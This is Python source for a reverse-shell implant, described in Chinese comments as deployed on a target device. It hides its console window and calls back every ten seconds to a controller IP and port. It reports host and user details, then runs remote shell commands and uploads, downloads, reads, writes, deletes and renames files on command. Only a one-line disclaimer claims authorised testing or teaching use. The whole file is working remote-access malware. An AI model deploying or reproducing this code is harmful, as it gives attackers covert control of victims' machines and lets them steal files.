# -*- coding: utf-8 -*-
"""
反向连接服务端 - 部署在目标设备上
静默运行(无CMD窗口)，每10秒主动连接监听端
连接成功后保持长连接，等待监听端下发命令并执行

仅供授权安全测试与教学使用
"""

import socket
import json
import base64
import subprocess
import os
import platform
import time
import struct
import threading
import datetime
import ctypes
import sys
import string

# ============== 配置 ==============
LISTENER_HOST = "127.0.0.1"   # 监听端IP（改为你的控制端IP）
LISTENER_PORT = 4444           # 监听端端口
RECONNECT_INTERVAL = 10        # 重连间隔(秒)
# ==================================

# 全局工作目录（跨命令持久化，解决 cd 不生效问题）
current_cwd = os.getcwd()


def hide_console():
    """隐藏自身的控制台窗口（即使是python.exe启动也不会显示黑框）"""
    if platform.system() == 'Windows':
        try:
            # 获取当前进程关联的控制台窗口句柄
            hwnd = ctypes.windll.kernel32.GetConsoleWindow()
            if hwnd:
                # SW_HIDE = 0，隐藏窗口
                ctypes.windll.user32.ShowWindow(hwnd, 0)
        except Exception:
            pass


def send_msg(sock, msg):
    """发送JSON消息(带4字节长度头)"""
    data = json.dumps(msg).encode('utf-8')
    sock.sendall(struct.pack('>I', len(data)) + data)


def recvall(sock, n):
    """接收指定字节数"""
    data = b''
    while len(data) < n:
        try:
            packet = sock.recv(n - len(data))
        except (ConnectionResetError, OSError):
            return None
        if not packet:
            return None
        data += packet
    return data


def recv_msg(sock):
    """接收JSON消息"""
    raw_len = recvall(sock, 4)
    if not raw_len:
        return None
    msg_len = struct.unpack('>I', raw_len)[0]
    data = recvall(sock, msg_len)
    if data is None:
        return None
    return json.loads(data.decode('utf-8', errors='replace'))


def b64e(text):
    """Base64编码"""
    return base64.b64encode(text.encode('utf-8')).decode('ascii')


def b64d(b64_str):
    """Base64解码"""
    try:
        return base64.b64decode(b64_str).decode('utf-8', errors='replace')
    except Exception:
        return ''


def get_no_window_flag():
    """获取不弹出CMD窗口的标志"""
    if platform.system() == 'Windows':
        return subprocess.CREATE_NO_WINDOW
    return 0


def get_system_info():
    """收集目标设备信息"""
    hostname = socket.gethostname()
    try:
        ip = socket.gethostbyname(hostname)
    except Exception:
        ip = 'unknown'

    try:
        import getpass
        username = getpass.getuser()
    except Exception:
        username = os.environ.get('USERNAME', os.environ.get('USER', 'unknown'))

    cwd = current_cwd
    try:
        disk_free = os.statvfs(cwd).f_bavail * os.statvfs(cwd).f_frsize
        disk_total = os.statvfs(cwd).f_blocks * os.statvfs(cwd).f_frsize
    except AttributeError:
        disk_free = 0
        disk_total = 0

    return {
        'type': 'register',
        'os': platform.system() + ' ' + platform.release(),
        'php_ver': 'PyClient-1.0',
        'hostname': hostname,
        'server_ip': ip,
        'whoami': username,
        'user': username,
        'cwd': cwd,
        'web_root': os.path.dirname(os.path.abspath(__file__)),
        'disk_free': disk_free,
        'disk_total': disk_total,
        'disable_func': 'none',
        'php_uname': f'{platform.system()} {platform.node()} {platform.release()} {platform.machine()}',
    }


def exec_command(cmd):
    """执行系统命令(不弹出CMD窗口)，支持 cd 持久化"""
    global current_cwd
    if not cmd:
        return '(no output)'

    cmd_stripped = cmd.strip()

    # --- 处理 cd 命令（持久化到 current_cwd）---
    if cmd_stripped.lower() == 'cd' or cmd_stripped.lower() == 'cd.':
        return current_cwd
    if cmd_stripped.lower().startswith('cd ') or cmd_stripped.lower().startswith('cd\\'):
        target = cmd_stripped[2:].strip()
        if not target:
            return current_cwd
        # 处理相对/绝对路径
        if os.path.isabs(target):
            new_dir = target
        else:
            new_dir = os.path.join(current_cwd, target)
        new_dir = os.path.realpath(new_dir)
        if os.path.isdir(new_dir):
            current_cwd = new_dir
            return current_cwd
        else:
            return f'The system cannot find the path specified: {target}'

    # --- 处理盘符切换 (如 "C:" "D:") ---
    if len(cmd_stripped) == 2 and cmd_stripped[1] == ':':
        drive = cmd_stripped[0].upper() + ':\\'
        if os.path.isdir(drive):
            current_cwd = drive
            return current_cwd
        else:
            return f'The system cannot find the drive specified: {cmd_stripped}'

    try:
        result = subprocess.run(
            cmd, shell=True, capture_output=True, text=True,
            timeout=30, creationflags=get_no_window_flag(),
            cwd=current_cwd
        )
        output = (result.stdout or '') + (result.stderr or '')
        return output if output else '(no output)'
    except subprocess.TimeoutExpired:
        return 'Error: Command timed out (30s)'
    except Exception as e:
        return f'Error: {e}'


def list_drives():
    """列出所有可用盘符"""
    drives = []
    if platform.system() == 'Windows':
        for letter in string.ascii_uppercase:
            drive = f'{letter}:\\'
            if os.path.exists(drive):
                try:
                    stat = os.statvfs(drive)
                    free = stat.f_bavail * stat.f_frsize
                    total = stat.f_blocks * stat.f_frsize
                except Exception:
                    free = 0
                    total = 0
                drives.append({
                    'name': f'{letter}:',
                    'type': 'drive',
                    'size': total,
                    'free': free,
                    'label': f'{letter}: 本地磁盘',
                })
    else:
        drives.append({
            'name': '/',
            'type': 'drive',
            'size': 0,
            'free': 0,
            'label': 'root',
        })
    return drives


def list_directory(path):
    """列出目录内容，支持盘符列表"""
    global current_cwd

    # 特殊路径：DRIVES 表示显示所有盘符
    if path == 'DRIVES' or path == 'drives://':
        drive_list = list_drives()
        items = []
        for d in drive_list:
            items.append({
                'name': d['name'],
                'type': 'drive',
                'size': d.get('size', 0),
                'perms': '',
                'mtime': '',
            })
        return {
            'status': 'ok',
            'path': 'DRIVES',
            'parent': '',
            'items': items,
        }

    if not path:
        path = current_cwd
    path = os.path.realpath(path)
    if not os.path.isdir(path):
        return {'status': 'error', 'msg': 'Not a directory'}

    # 更新工作目录
    current_cwd = path

    items = []
    try:
        for name in os.listdir(path):
            full = os.path.join(path, name)
            stat = os.stat(full)
            mtime = datetime.datetime.fromtimestamp(stat.st_mtime).strftime('%Y-%m-%d %H:%M:%S')
            items.append({
                'name': name,
                'type': 'dir' if os.path.isdir(full) else 'file',
                'size': stat.st_size if os.path.isfile(full) else 0,
                'perms': oct(stat.st_mode)[-4:],
                'mtime': mtime,
            })
    except PermissionError:
        return {'status': 'error', 'msg': 'Permission denied'}

    # 计算父目录：盘根目录的父级是 DRIVES
    parent = os.path.dirname(path)
    is_drive_root = (len(path) == 3 and path[1:] == ':\\')
    if is_drive_root or parent == path:
        parent = 'DRIVES'

    return {
        'status': 'ok',
        'path': path.replace('\\', '/'),
        'parent': parent.replace('\\', '/') if parent else '',
        'items': items,
    }


def handle_command(cmd_msg):
    """处理监听端下发的命令"""
    action = cmd_msg.get('action', '')

    if action == 'exec':
        command = b64d(cmd_msg.get('cmd', ''))
        output = exec_command(command)
        return {'status': 'ok', 'action': 'exec', 'data': output}

    elif action == 'ls':
        path = b64d(cmd_msg.get('path', ''))
        return {**list_directory(path), 'action': 'ls'}

    elif action == 'download':
        file_path = b64d(cmd_msg.get('path', ''))
        if os.path.isfile(file_path):
            with open(file_path, 'rb') as f:
                content = base64.b64encode(f.read()).decode('ascii')
            return {'status': 'ok', 'action': 'download', 'data': content}
        return {'status': 'error', 'action': 'download', 'data': 'File not found'}

    elif action == 'upload':
        path = b64d(cmd_msg.get('path', ''))
        content = base64.b64decode(cmd_msg.get('content', ''))
        try:
            with open(path, 'wb') as f:
                f.write(content)
            return {'status': 'ok', 'action': 'upload', 'msg': 'Upload successful'}
        except Exception as e:
            return {'status': 'error', 'action': 'upload', 'msg': str(e)}

    elif action == 'read':
        file_path = b64d(cmd_msg.get('path', ''))
        if os.path.isfile(file_path):
            with open(file_path, 'r', encoding='utf-8', errors='replace') as f:
                content = b64e(f.read())
            return {'status': 'ok', 'action': 'read', 'data': content}
        return {'status': 'error', 'action': 'read', 'data': 'Cannot read file'}

    elif action == 'save':
        path = b64d(cmd_msg.get('path', ''))
        content = base64.b64decode(cmd_msg.get('content', ''))
        try:
            with open(path, 'wb') as f:
                f.write(content)
            return {'status': 'ok', 'action': 'save', 'msg': 'Save successful'}
        except Exception as e:
            return {'status': 'error', 'action': 'save', 'msg': str(e)}

    elif action == 'delete':
        path = b64d(cmd_msg.get('path', ''))
        try:
            if os.path.isdir(path):
                import shutil
                shutil.rmtree(path)
            elif os.path.isfile(path):
                os.remove(path)
            else:
                return {'status': 'error', 'action': 'delete', 'msg': 'Path not found'}
            return {'status': 'ok', 'action': 'delete'}
        except Exception as e:
            return {'status': 'error', 'action': 'delete', 'msg': str(e)}

    elif action == 'rename':
        old = b64d(cmd_msg.get('old', ''))
        new = b64d(cmd_msg.get('new', ''))
        try:
            os.rename(old, new)
            return {'status': 'ok', 'action': 'rename'}
        except Exception as e:
            return {'status': 'error', 'action': 'rename', 'msg': str(e)}

    elif action == 'mkdir':
        path = b64d(cmd_msg.get('path', ''))
        try:
            os.makedirs(path, exist_ok=True)
            return {'status': 'ok', 'action': 'mkdir'}
        except Exception as e:
            return {'status': 'error', 'action': 'mkdir', 'msg': str(e)}

    elif action == 'chmod':
        path = b64d(cmd_msg.get('path', ''))
        mode = int(cmd_msg.get('mode', '644'), 8)
        try:
            os.chmod(path, mode)
            return {'status': 'ok', 'action': 'chmod'}
        except Exception as e:
            return {'status': 'error', 'action': 'chmod', 'msg': str(e)}

    elif action == 'pwd':
        return {'status': 'ok', 'action': 'pwd', 'data': current_cwd}

    elif action == 'get_cwd':
        return {'status': 'ok', 'action': 'get_cwd', 'data': current_cwd}

    elif action == 'list_drives':
        return {'status': 'ok', 'action': 'list_drives', 'drives': list_drives()}

    elif action == 'ping':
        # 心跳响应
        return {'status': 'ok', 'action': 'ping'}

    return {'status': 'error', 'msg': f'Unknown action: {action}'}


def serve_connection(sock):
    """处理已建立的连接 - 等待命令并执行"""
    while True:
        try:
            cmd_msg = recv_msg(sock)
            if cmd_msg is None:
                return  # 连接断开

            result = handle_command(cmd_msg)
            send_msg(sock, result)

        except (ConnectionResetError, BrokenPipeError, OSError):
            return
        except Exception:
            return


def main():
    """主循环 - 每10秒尝试连接监听端，连接成功后保持长连接"""
    while True:
        sock = None
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(15)  # 仅用于连接阶段超时
            sock.connect((LISTENER_HOST, LISTENER_PORT))

            # 连接成功后，取消超时，进入阻塞模式（不会因超时而断开重连）
            sock.settimeout(None)

            # 发送注册信息
            info = get_system_info()
            send_msg(sock, info)

            # 进入命令处理循环（长连接，直到连接真正断开才退出）
            serve_connection(sock)

        except Exception:
            pass
        finally:
            if sock:
                try:
                    sock.close()
                except Exception:
                    pass

        # 只有连接断开后才会走到这里，等待重连
        time.sleep(RECONNECT_INTERVAL)


if __name__ == '__main__':
    hide_console()  # 启动时立即隐藏控制台窗口
    main()
